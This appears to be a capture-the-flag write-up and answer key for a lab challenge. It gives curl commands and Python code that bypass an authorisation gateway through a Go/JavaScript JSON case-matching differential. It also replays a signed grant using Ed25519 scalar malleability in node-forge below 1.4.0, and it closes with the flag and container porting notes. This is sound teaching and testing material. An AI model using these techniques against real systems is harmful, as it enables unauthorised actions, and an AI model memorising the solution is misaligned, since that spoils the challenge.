# Writeup — Landfall

**Prerequisites:** an HTTP client that lets you control the request body byte for byte
(`curl`, or anything scripted). Python 3 for the final arithmetic. No browser required.

Because `WORLD_SEED` is baked into the Dockerfile as a fixed constant
(`hackinghub-landfall-01`), **every instance built from this image generates the
identical world** — the exact values below are real, not illustrative, and will
reproduce on any fresh container from this image. `$B` is the instance base URL.

---

## The chain, in one paragraph

Three dependent stages. (1) The gateway (Go) and the broadcast centre (Node) parse the
*same bytes* differently — Go's `encoding/json` matches object members
case-insensitively and assigns in document order, JavaScript's key lookup is
case-sensitive — so a duplicated member in two cases makes the gateway authorise
`preview` while the broadcast centre executes `dispatch`, on the one submission path
that still forwards the original bytes. (2) Eleven archived, Ed25519-signed capability
grants; exactly one satisfies all four predicates (authority, severity, geographic
coverage, validity window) — the other ten each fail a *different* one. (3) The replay
ledger is keyed on signature bytes, and node-forge < 1.4.0 doesn't range-check the
Ed25519 scalar `S < L` (RFC 8032 §5.1) — so `S + n·L` re-encodings of the viable grant
all still verify, each with a different hash. Two are already spent in the seeded
incident; you need an unspent `n`.

---

## Step 1 — Take the credential and the message on air

```bash
curl -s $B/ | grep -oP '(?<=<code>)[^<]+'
```

```
r.tolm
842aeefec57c
observer
NAA-07
```

```bash
TOK=$(curl -s -X POST $B/api/v1/session -H 'Content-Type: application/json' \
  -d '{"operator":"r.tolm","passphrase":"842aeefec57c"}' | jq -r .token)
curl -s $B/feed/cap/current
```

Role `observer`, authority `NAA-07` — *not* the one under the evacuation order. From
the CAP document, build the reference triple (CAP v1.2 defines `references` as a
space-delimited list of `sender,identifier,sent` triples — published in
`/api/v1/schema` under `cap.members.references`):

```
alerts@anwa.astrenia.test,ANWA-CAP-760dca1a-7377,2026-11-07T02:53:00+00:00
```

A `Cancel` that doesn't name the on-air message is refused with
`cap.references_mismatch`, so this exact string is needed at the very end.

---

## Step 2 — Hit the policy wall

```bash
curl -s -X POST $B/api/v1/orders -H "Authorization: Bearer $TOK" \
  -H 'Content-Type: application/json' -d '{"operation":"dispatch"}'
```

`403 policy.role_required` — `dispatch` needs role `dispatcher`, and every dispatcher
assignment was revoked. The gateway refused *before* anything downstream saw the
request: the gateway is deciding, and something else is executing.

---

## Step 3 — Find the v1 passthrough

`/api/v1/schema` lists three submission paths and says two were rewritten with a
validating decoder; one is still the v1 passthrough. Probe each with a duplicated
member:

```bash
for P in /api/v1/orders /api/v1/orders/batch /api/v1/orders/staged; do
  printf '%s -> ' "$P"
  curl -s -X POST $B$P -H "Authorization: Bearer $TOK" \
    -H 'Content-Type: application/json' \
    -d '{"operation":"preview","OPERATION":"preview"}' | jq -r '.error // .status'
done
```

```
/api/v1/orders       -> duplicate_member
/api/v1/orders/batch -> duplicate_member
/api/v1/orders/staged -> null            <-- the passthrough
```

Go's `encoding/json` resolves object members preferring an exact match but also
accepting a case-insensitive one, assigning in document order — a later case-variant
member overwrites an earlier exact one. JavaScript's `body.operation` reads only the
exact key. Put `operation` first and a case variant last:

```json
{"operation":"dispatch", ... ,"OPERATION":"preview"}
```

The gateway resolves `preview`, authorises it for an observer, and — on the
passthrough path only — forwards the *original bytes*, unchanged. The broadcast centre
reads `dispatch`. Confirm before building the full request: the response carries
`X-Authorized-Operation: preview` while the body is what the broadcast centre returned
for a dispatch.

> A **plain duplicate** (`"operation"` twice, same case) does not work — both runtimes
> take the last value and agree. The divergence is specifically case-insensitive field
> matching, not duplicate-key confusion.

---

## Step 4 — The scope wall

```bash
curl -s -X POST $B/api/v1/grant -H "Authorization: Bearer $TOK" | jq
```

A grant scoped to your own authority, `sev_max: Minor`, `scope.derived_from:
credential.authority` — server-derived, no parameter to tamper with. Sending a
`Cancel` under it gets `authorization.scope_insufficient`, naming the authority the
affected area is actually held by and the severity required.

---

## Step 5 — Select the one archived grant that reaches

```bash
curl -s $B/reference/authorities | jq          # who owns the affected area
curl -s $B/feed/cap/archive | jq -r '.alerts[].href' | while read H; do
  curl -s $B$H | grep -oP '(?<=Ed25519\): )\{.*\}'
done
```

Each grant is `{"payload": <base64url claims>, "sig": <base64url 64 bytes>}`. Decode
the payload and test four predicates against the register and `/reference/clock`:

1. `auth` equals the authority that owns the affected geocodes (`NAA-02` on this seed);
2. `sev_max` is `Extreme`;
3. `geo` covers **every** geocode in the affected area;
4. `nbf <= operational_time <= exp`.

**Exactly one of the eleven satisfies all four** (`G-03c1c48f8e` on this seed). The
other ten each fail a different predicate — filtering on any single one finds nothing.
Validity is evaluated against the operational clock the gateway publishes
(`2026-11-07T03:26:00Z`), never your wall clock.

---

## Step 6 — Hit the replay wall

Submit a `Cancel` under that grant, verbatim: `409 authorization.replayed`.

```bash
curl -s $B/audit/ledger -H "Authorization: Bearer $TOK" | jq
```

`dedup_key: sig_sha256` — single use is enforced on the **signature bytes**, not on
`jti`. Those are only the same statement if a signature is unique.

---

## Step 7 — Read the assurance finding

The ledger carries a `verifier_disagreement` entry:

```
noncanonical_scalar: scalar S not reduced modulo group order;
accepted downstream, rejected by RFC 8032 conformant verifier
```

RFC 8032 §5.1 requires the scalar `S` in the second half of an Ed25519 signature to
satisfy `0 <= S < L`, where `L = 2^252 + 27742317777372353535851937790883648493`.
Verification computes `[S]B = R + [k]A`; since `[L]B` is the identity element,
`S + n·L` satisfies the same equation for any `n`. node-forge < 1.4.0 (the broadcast
centre's verifier) doesn't range-check `S` and accepts every one of those encodings —
each hashing differently, so a ledger keyed on signature bytes never recognises them as
the same authorisation. This is CVE-2026-33895 / CERT/CC VU#725167, fixed in node-forge
1.4.0.

---

## Step 8 — Produce an encoding the ledger has not seen

```python
L = 2**252 + 27742317777372353535851937790883648493
sig = b64u_decode(grant["sig"])            # 64 bytes: R || S
R, S = sig[:32], int.from_bytes(sig[32:], "little")
alias = R + ((S + n * L) % (2**256)).to_bytes(32, "little")
```

`n = 1` is **already spent** — that's the encoding used in the seeded incident, and
it's in the ledger. Use `n >= 2`; roughly a dozen values fit in 32 bytes and any unspent
one works.

Final submission, on the passthrough path (`/api/v1/orders/staged` on this seed):

```json
{
  "operation": "dispatch",
  "payload": {
    "msgType": "Cancel",
    "severity": "Extreme",
    "headline": "CANCELLATION - PREVIOUS EVACUATION INSTRUCTION WITHDRAWN",
    "references": "alerts@anwa.astrenia.test,ANWA-CAP-760dca1a-7377,2026-11-07T02:53:00+00:00",
    "area": ["AS-BRA", "AS-HIG"]
  },
  "authorization": { "payload": "<viable grant payload>", "sig": "<S+2L, base64url>" },
  "OPERATION": "preview"
}
```

```json
{ "status": "BROADCAST", "channel": "CBS-4370", "cancelled": "ANWA-CAP-760dca1a-7377",
  "flag": "flag{s_plus_nL_scalar_malleability_a17c4f9e}" }
```

## Running the reference solver

```bash
python3 dev/assets/solver.py http://HOST:PORT
```

It starts from the base URL alone and discovers everything else. Standard library
only. Confirmed working against the built image in this port — see "Verification
performed" below.

## Valid alternate paths

- Any case variant works for the shadow member — `OPERATION`, `Operation`, `oPeRaTiOn`.
- Any unspent `n >= 2` in `S + n·L` is accepted; there's no single correct signature.
- The scalar disagreement can be independently confirmed with OpenSSL, libsodium,
  Python `cryptography`, or Go's stdlib instead of reading the assurance entry.

## Closed shortcuts

- Sending `operation: dispatch` directly: refused by policy at the gateway.
- The case variant on either rewritten path: refused with `duplicate_member`.
- Replaying the viable grant verbatim, or the incident's `S+1L` bytes from the audit
  log: both are recorded as consumed.
- Tampering with the grant payload: `authorization.signature_invalid`.
- Forging a signature outright: requires the private key, which exists in no
  container the player can reach.

## Troubleshooting

| Symptom | Cause |
|---|---|
| `cap.references_mismatch` | the triple isn't byte-exact; check the `sent` offset format |
| `authorization.scope_insufficient` naming an authority | wrong grant, or the area geocodes aren't all covered by `geo` |
| `authorization.expired` | that grant's window doesn't contain `operational_time` |
| `authorization.replayed` on every `n` | reusing `n=0` or `n=1`; both are spent |
| `403 policy.role_required` | the shadow member is missing, misordered, or you're on a rewritten path |
| `429 quota.exhausted` | 60 submissions per 8-minute window; replenishes in place |

---

## Porting notes — what changed to fit this platform

The original challenge design was built for a two-container
Docker Compose topology: `portal` (Go, published) and `cbc` (Node, on a Compose network
marked `internal: true`, no published port, holds `FLAG`). This platform runs one
container per player from a single Dockerfile with no Compose and no `docker build`
arguments, so the topology had to change without changing any application logic.

| What | Before | After |
|---|---|---|
| Containers | 2 (`portal`, `cbc`), separate Compose networks | 1 — both processes launched by `entrypoint.sh` inside the same container |
| `cbc` isolation | Compose network `internal: true` | `server.js`'s `srv.listen(PORT, ...)` bind address changed from `0.0.0.0` to `127.0.0.1` — one line. A loopback-bound service is unreachable from outside the container's network namespace regardless of what gets published, which is the same guarantee the internal network gave, just enforced at the bind layer instead of the network layer |
| `WORLD_SEED`, `FLAG` | Required `docker run -e`, unique per team via a CTFd-style launcher | Baked into the Dockerfile as fixed `ENV` constants — matches this platform's single static-flag model (`flags.json`). Every instance built from this image is byte-identical, which is safe here since nothing about the challenge depends on per-team uniqueness for fairness (the puzzle itself, not the seed, is the difficulty) |
| `INTERNAL_TOKEN` | Required `docker run -e`, generated per stack | Generated randomly inside `entrypoint.sh` at container boot (`node -e "crypto.randomBytes(...)"`), exported to both processes before they start — no external input needed |
| Compose-level hardening (`read_only`, `cap_drop`, `mem_limit`, `pids_limit`, per-service healthchecks) | Set per-service in `docker-compose.yml` | Not expressible in a single Dockerfile; left to this platform's own container orchestration layer. A single `HEALTHCHECK` (the gateway's own `naog healthcheck` subcommand) is kept |
| Signal handling | Compose `stop_grace_period` per service | `entrypoint.sh` traps `TERM`/`INT`, forwards to both child processes, waits, and propagates the gateway's exit code; `tini` is `PID 1` for correct zombie reaping |
| Base image | Multi-stage → `scratch` for `portal`, stripped `node:22-alpine` for `cbc` | Single multi-stage: `golang:1.22-alpine` build stage (unchanged), final stage is `node:22-alpine` (needs a shell to run the entrypoint and both processes; `scratch` can't host that) |

Every route, error code, JSON schema, the world generator, the assurance pass, and the
`node-forge` version pin (exactly `1.3.3`, unchanged) are identical to the original
source — nothing about the actual challenge was altered.

### Verification performed in this environment

**Build and boot**
- Full `docker build --no-cache` from a clean state (not relying on a cached, possibly
  stale layer) — succeeds.
- Measured: 182 MB image, healthy ~420 ms after container start.
- Confirmed clean shutdown on `docker stop` / `docker restart` (SIGTERM forwarded to
  both processes by `entrypoint.sh`, both exit, gateway's exit code propagates).

**The solve chain itself**
- Ran the **unmodified** reference solver (`dev/assets/solver.py`) against a cold
  container end to end, twice independently (see determinism below) — full three-stage
  chain completed both times, correct flag returned both times.

**Determinism (the fixed-seed guarantee the flag format depends on)**
- Built two independent containers from the same image (`landfall-a`, `landfall-b`).
  Both produced byte-identical world fingerprints (same `seed_fp`, same operator
  credential, same seam path, same viable-grant authority) — confirms `WORLD_SEED`
  baked into the Dockerfile reproduces the identical world every time, as intended.
- Solved both independently; both returned the identical flag, with no cross-instance
  interference (each container's replay ledger is entirely separate in-memory state).

**Repeat play / relaunch hygiene**
- Re-ran the solver a second time against an *already-solved* container: it correctly
  detected `n=2` as now-replayed (`409 authorization.replayed`) and self-corrected to
  `n=3`, succeeding again — repeat play doesn't brick an instance.
- `docker restart` on a solved container: post-restart, `cbc`'s in-memory spent-set
  reset to exactly the two baseline historical entries (`spent=2`, matching a cold
  boot), and `n=2` worked again immediately — matches the original design's "relaunch
  restores a clean world, fresh ledger, clean quota" guarantee, now proven rather than
  assumed.

**Security boundary**
- From *inside* the container's own network namespace
  (`docker exec ... cat /proc/net/tcp`), confirmed `cbc` is bound to `127.0.0.1:9000`
  only, not `0.0.0.0`.
- Confirmed the flag is not present in any player-visible portal response (`/`,
  `/api/v1/schema`, `/reference/*`, `/feed/cap/*`) by grepping every one for
  `flag{...}`.
- Confirmed unauthenticated requests to the submission, ledger, and internal-consumed
  routes are refused (401 / 401 / 404).
- Confirmed a verbatim replay and the incident's own `S+1L` bytes are both refused with
  `authorization.replayed`.

**Input robustness (re-tested with a valid session token, so requests actually reach
body-parsing rather than being rejected by the auth check first)**
- Malformed JSON, an empty body, `payload: null`, `authorization` as the wrong JSON
  type, and a >64 KiB body all returned controlled 4xx (`body.malformed`,
  `body.too_large`, `cap.references_missing`, etc.) — never a 5xx, never a crash.
- A syntactically-valid but semantically-garbage authorization object
  (non-base64 `payload`/`sig`) was handled as a normal validation failure, not an
  exception.
- `/healthz` stayed `200 ok` throughout all of the above.
- Confirmed `RateLimit-Limit` / `RateLimit-Remaining` / `RateLimit-Reset` headers are
  present and decrementing correctly on metered endpoints.

**What was not re-run:** `dev/tests/run_tests.py` (the original's 24-test harness)
assumes the pre-port two-Dockerfile layout (`dev/src/portal`, `dev/src/cbc` as
separate processes/ports) and Compose-specific invariants that no longer apply.
Rewriting it to target the merged image was judged lower value than the manual pass
above, which exercises the actual shipped artifact directly rather than an adapted
test double. Not run, not silently assumed passing.

### Not yet re-verified (carried over from the original's own risk list, still open)

- **Docker Desktop for Windows' port-proxy quirk.** Explicitly publishing `cbc`'s port
  (9000) alongside the gateway's showed a TCP handshake completing but zero bytes
  returned ("empty reply"), rather than an immediate connection refusal. The namespace
  inspection above confirms this is Docker Desktop's own host-side proxy failing to
  reach a backend that isn't actually listening on that interface — not a real path to
  `cbc` — but this specific check should be re-run on whatever container runtime this
  platform actually deploys on (almost certainly native Linux Docker Engine, where this
  ambiguity doesn't exist) before relying on it in production.
- Base image tags (`golang:1.22-alpine`, `node:22-alpine`) are not digest-pinned.
- The original's outstanding name-collision/trademark check (Astrenia, ANWA, NAOG,
  CBC-N, UMBER TIDE, Cyclone Meren, all district names) was not repeated here.
- A `node-forge` 1.3.3 dependency audit for anything RCE-capable beyond the intended
  Ed25519 mechanic was not repeated here; the original's own mitigations (stripped
  npm/build toolchain from the runtime image, only the `ed25519` module invoked) are
  preserved unchanged.
